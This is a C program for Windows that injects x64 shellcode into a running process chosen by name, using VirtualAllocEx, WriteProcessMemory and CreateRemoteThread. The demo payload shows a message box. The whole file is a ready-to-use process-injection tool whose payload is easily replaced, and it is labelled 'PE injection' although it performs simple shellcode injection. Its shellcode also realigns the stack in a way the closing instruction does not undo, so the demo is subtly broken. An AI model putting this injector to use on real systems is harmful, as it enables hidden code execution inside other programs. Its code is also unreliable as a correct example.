#include <windows.h>
#include <stdio.h>
#include <TlHelp32.h>

// Function to get process ID by name
DWORD GetProcessIdByName(const char* processName) {
    DWORD processId = 0;
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (hSnapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32 processEntry;
        processEntry.dwSize = sizeof(PROCESSENTRY32);

        if (Process32First(hSnapshot, &processEntry)) {
            do {
                if (_stricmp(processEntry.szExeFile, processName) == 0) {
                    processId = processEntry.th32ProcessID;
                    break;
                }
            } while (Process32Next(hSnapshot, &processEntry));
        }
        CloseHandle(hSnapshot);
    }
    return processId;
}

// Shellcode for a MessageBox
unsigned char shellcode[] = {
    0x48, 0x83, 0xEC, 0x28,                   // sub rsp, 28h
    0x48, 0x83, 0xE4, 0xF0,                   // and rsp, -16
    0x48, 0xB9, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // mov rcx, 0 (NULL)
    0x48, 0xBA, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // mov rdx, offset "PE Injection successful!"
    0x49, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // mov r8, offset "PE Injection Demo"
    0x49, 0xB9, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // mov r9, 0 (MB_OK)
    0x48, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // mov rax, address of MessageBoxA
    0xFF, 0xD0,                               // call rax
    0x48, 0x83, 0xC4, 0x28,                   // add rsp, 28h
    0xC3                                      // ret
};

int main(int argc, char* argv[]) {
    if (argc < 2) {
        printf("Usage: PEInjector.exe <process_name>\n");
        printf("Example: PEInjector.exe notepad.exe\n");
        return 1;
    }

    const char* processName = argv[1];

    printf("PE Injector starting...\n");
    printf("Target process: %s\n", processName);

    // Get the target process ID
    printf("Looking for target process '%s'...\n", processName);
    DWORD processId = GetProcessIdByName(processName);
    if (processId == 0) {
        printf("Process '%s' not found. Make sure it's running.\n", processName);
        return 1;
    }

    printf("Target process '%s' found with PID: %d\n", processName, processId);

    // Open the target process
    printf("Opening handle to target process...\n");
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (hProcess == NULL) {
        printf("Failed to open process. Error code: %d\n", GetLastError());
        return 1;
    }

    // Get address of MessageBoxA function
    HMODULE hUser32 = LoadLibraryA("user32.dll");
    if (!hUser32) {
        printf("Failed to load user32.dll\n");
        CloseHandle(hProcess);
        return 1;
    }

    FARPROC pMessageBoxA = GetProcAddress(hUser32, "MessageBoxA");
    if (!pMessageBoxA) {
        printf("Failed to get address of MessageBoxA\n");
        CloseHandle(hProcess);
        return 1;
    }

    // Allocate memory for strings in target process
    const char* strText = "PE Injection successful!";
    const char* strCaption = "PE Injection Demo";

    LPVOID remoteStrText = VirtualAllocEx(hProcess, NULL, strlen(strText) + 1,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    LPVOID remoteStrCaption = VirtualAllocEx(hProcess, NULL, strlen(strCaption) + 1,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    // Write strings to target process memory
    WriteProcessMemory(hProcess, remoteStrText, strText, strlen(strText) + 1, NULL);
    WriteProcessMemory(hProcess, remoteStrCaption, strCaption, strlen(strCaption) + 1, NULL);

    // Update shellcode with addresses
    *(LPVOID*)(shellcode + 10) = NULL; // rcx = NULL
    *(LPVOID*)(shellcode + 20) = remoteStrText; // rdx = text
    *(LPVOID*)(shellcode + 30) = remoteStrCaption; // r8 = caption
    *(DWORD*)(shellcode + 40) = MB_OK; // r9 = MB_OK
    *(LPVOID*)(shellcode + 50) = pMessageBoxA; // rax = MessageBoxA

    // Allocate memory for shellcode in target process
    SIZE_T shellcodeSize = sizeof(shellcode);
    printf("Allocating %zu bytes for shellcode...\n", shellcodeSize);

    LPVOID remoteShellcode = VirtualAllocEx(hProcess, NULL, shellcodeSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remoteShellcode) {
        printf("Failed to allocate shellcode memory. Error: %d\n", GetLastError());
        CloseHandle(hProcess);
        return 1;
    }

    // Write shellcode to target process
    printf("Writing shellcode to address: 0x%p\n", remoteShellcode);
    if (!WriteProcessMemory(hProcess, remoteShellcode, shellcode, shellcodeSize, NULL)) {
        printf("Failed to write shellcode. Error: %d\n", GetLastError());
        VirtualFreeEx(hProcess, remoteShellcode, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    // Create remote thread to execute shellcode
    printf("Creating remote thread to execute shellcode...\n");
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)remoteShellcode,
        NULL, 0, NULL);
    if (!hThread) {
        printf("Failed to create remote thread. Error: %d\n", GetLastError());
        VirtualFreeEx(hProcess, remoteShellcode, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    printf("Thread created successfully. Waiting for completion...\n");
    WaitForSingleObject(hThread, INFINITE);

    DWORD exitCode = 0;
    GetExitCodeThread(hThread, &exitCode);
    printf("Thread completed with exit code: %d\n", exitCode);

    // Clean up
    CloseHandle(hThread);
    VirtualFreeEx(hProcess, remoteShellcode, 0, MEM_RELEASE);
    VirtualFreeEx(hProcess, remoteStrText, 0, MEM_RELEASE);
    VirtualFreeEx(hProcess, remoteStrCaption, 0, MEM_RELEASE);
    CloseHandle(hProcess);

    printf("PE injection completed successfully!\n");
    return 0;
}